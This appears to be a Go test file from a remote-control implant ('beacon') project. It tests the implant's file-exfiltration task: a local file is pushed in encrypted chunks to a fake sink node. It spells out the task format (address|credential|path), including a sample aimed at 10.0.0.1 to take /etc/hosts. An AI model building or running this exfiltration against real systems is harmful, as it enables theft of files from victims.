package main

// 回传方向（0xA6）的假文件节点：open → openok → chunk* → chunkok → end → endok。
//
// 与 pluginfs_test.go 的取件假节点成对：取件验的是 get/chunk/end，回传验的是
// push 方向的帧序与偏移对齐。两者共用同一套 fsproto 编解码与 AAD 方向约定，
// 所以这里复用 fsEncodeFrame / fsDecodeFrame / fsClient 的读写方法。

import (
	"bufio"
	"crypto/rand"
	"encoding/hex"
	"net"
	"os"
	"strings"
	"testing"

	"xuantong/tcpproto"
)

// fakeSinkNode 是一台只服务一次回传的文件节点。
type fakeSinkNode struct {
	ln     net.Listener
	cred   string
	route  string
	stored []byte // 收到的对象内容
	name   string
	key    string // 文件节点落盘后返回的对象 key
}

// startFakeSinkNode 起一台回传假节点；返回文档对象与停止函数。
func startFakeSinkNode(t *testing.T, route, objectKey string) *fakeSinkNode {
	t.Helper()
	cred := make([]byte, 16)
	if _, err := rand.Read(cred); err != nil {
		t.Fatal(err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	n := &fakeSinkNode{ln: ln, cred: hex.EncodeToString(cred), route: route, key: objectKey}
	t.Cleanup(func() { _ = ln.Close() })
	go func() {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		n.serve(conn, cred)
	}()
	return n
}

func (n *fakeSinkNode) serve(conn net.Conn, cred []byte) {
	defer conn.Close()
	if !(&fakeFileNode{}).upgrade(conn) {
		return
	}
	srv := &fsClient{conn: conn, br: bufio.NewReaderSize(conn, 32<<10)}

	// 握手（push 方向）：hello 用凭据加密，AAD 方向 req、会话为空。
	raw, err := srv.readMessage()
	if err != nil {
		return
	}
	hello, _, err := fsDecodeFrame(raw, cred, fsAAD(fsRequest, ""))
	if err != nil || hello.Op != fsOpPush {
		return
	}
	sessionKey := make([]byte, 16)
	if _, err := rand.Read(sessionKey); err != nil {
		return
	}
	const sessionID = "sink-test"
	ack := &fsFrame{Type: fsFrameHelloAck, Session: sessionID, Key: hex.EncodeToString(sessionKey)}
	pkt, err := fsEncodeFrame(ack, nil, cred, fsAAD(fsResponse, ""))
	if err != nil {
		return
	}
	if err := srv.writeFrame(wsOpBinary, pkt, false); err != nil {
		return
	}

	var got []byte
	aad := fsAAD(fsResponse, sessionID)
	for {
		raw, err := srv.readMessage()
		if err != nil {
			return
		}
		req, data, err := fsDecodeFrame(raw, sessionKey, fsAAD(fsRequest, sessionID))
		if err != nil {
			return
		}
		switch req.Type {
		case fsFrameOpen:
			n.name = req.Name
			reply, _ := fsEncodeFrame(&fsFrame{Type: fsFrameOpenOK, ObjectKey: n.key}, nil, sessionKey, aad)
			if err := srv.writeFrame(wsOpBinary, reply, false); err != nil {
				return
			}
		case fsFrameChunk:
			// 偏移必须与已收字节严格对齐，否则回 err（真实节点同样校验）。
			if req.Offset != int64(len(got)) {
				bad, _ := fsEncodeFrame(&fsFrame{Type: fsFrameErr, Error: "分片偏移不连续"}, nil, sessionKey, aad)
				_ = srv.writeFrame(wsOpBinary, bad, false)
				return
			}
			got = append(got, data...)
			ok, _ := fsEncodeFrame(&fsFrame{Type: fsFrameChunkOK, Received: int64(len(got))}, nil, sessionKey, aad)
			if err := srv.writeFrame(wsOpBinary, ok, false); err != nil {
				return
			}
		case fsFrameEnd:
			if req.Total != int64(len(got)) {
				bad, _ := fsEncodeFrame(&fsFrame{Type: fsFrameErr, Error: "总长不符"}, nil, sessionKey, aad)
				_ = srv.writeFrame(wsOpBinary, bad, false)
				return
			}
			n.stored = got
			done, _ := fsEncodeFrame(&fsFrame{Type: fsFrameEndOK, ObjectKey: n.key}, nil, sessionKey, aad)
			_ = srv.writeFrame(wsOpBinary, done, false)
			return
		default:
			return
		}
	}
}

// TestExfilPushesFile 端到端校验回传：读本地文件 → push → 对端收到的字节一致。
func TestExfilPushesFile(t *testing.T) {
	dir := t.TempDir()
	src := dir + string(os.PathSeparator) + "report.txt"
	payload := []byte(strings.Repeat("exfil-data-", 4000))
	if err := os.WriteFile(src, payload, 0o644); err != nil {
		t.Fatal(err)
	}

	node := startFakeSinkNode(t, "/r/abc", "obj-key-123")
	b := newTestBeacon(t)
	b.cfg.FileNode.PushRoute = "/r/abc"
	content := node.ln.Addr().String() + "|" + node.cred + "|" + src
	res := b.execute(tcpproto.Task{ID: "t", Type: "0xA6", Token: 5, Content: []byte(content)})
	if res.Status != tcpproto.StatusOK {
		t.Fatalf("回传应成功，实得状态 %d：%s", res.Status, res.Output)
	}
	if !bytesEqual(node.stored, payload) {
		t.Fatalf("对端收到的内容不符：%d 字节 vs %d 字节", len(node.stored), len(payload))
	}
	if node.name != "report.txt" {
		t.Fatalf("落地名不符：%q", node.name)
	}
	out := string(res.Output)
	if strings.Contains(out, node.cred) {
		t.Fatalf("回执泄漏凭据：%s", out)
	}
	if !strings.Contains(out, "obj-key-123") {
		t.Fatalf("回执应含对象 key：%s", out)
	}
}

// TestExfilRejectsMissingRoute 校验未配置路由时的口径（与 0xA5 一致）。
func TestExfilRejectsMissingRoute(t *testing.T) {
	b := newTestBeacon(t)
	res := b.execute(tcpproto.Task{ID: "t", Type: "0xA6", Token: 1,
		Content: []byte("10.0.0.1:27003|00112233445566778899aabbccddeeff|/etc/hosts")})
	if res.Status != tcpproto.StatusUnsupported {
		t.Fatalf("缺路由应回 unsupported，实得 %d：%s", res.Status, res.Output)
	}
}

// TestExfilRejectsDirectory 校验目录不能被回传（避免把整棵树读进内存）。
func TestExfilRejectsDirectory(t *testing.T) {
	b := newTestBeacon(t)
	b.cfg.FileNode.PushRoute = "/r/abc"
	dir := t.TempDir()
	res := b.execute(tcpproto.Task{ID: "t", Type: "0xA6", Token: 1,
		Content: []byte("127.0.0.1:1|00112233445566778899aabbccddeeff|" + dir)})
	if res.Status == tcpproto.StatusOK {
		t.Fatalf("目录不应被回传：%s", res.Output)
	}
	if !strings.Contains(string(res.Output), "目录") {
		t.Fatalf("错误信息应说明是目录：%s", res.Output)
	}
}

func bytesEqual(a, b []byte) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}
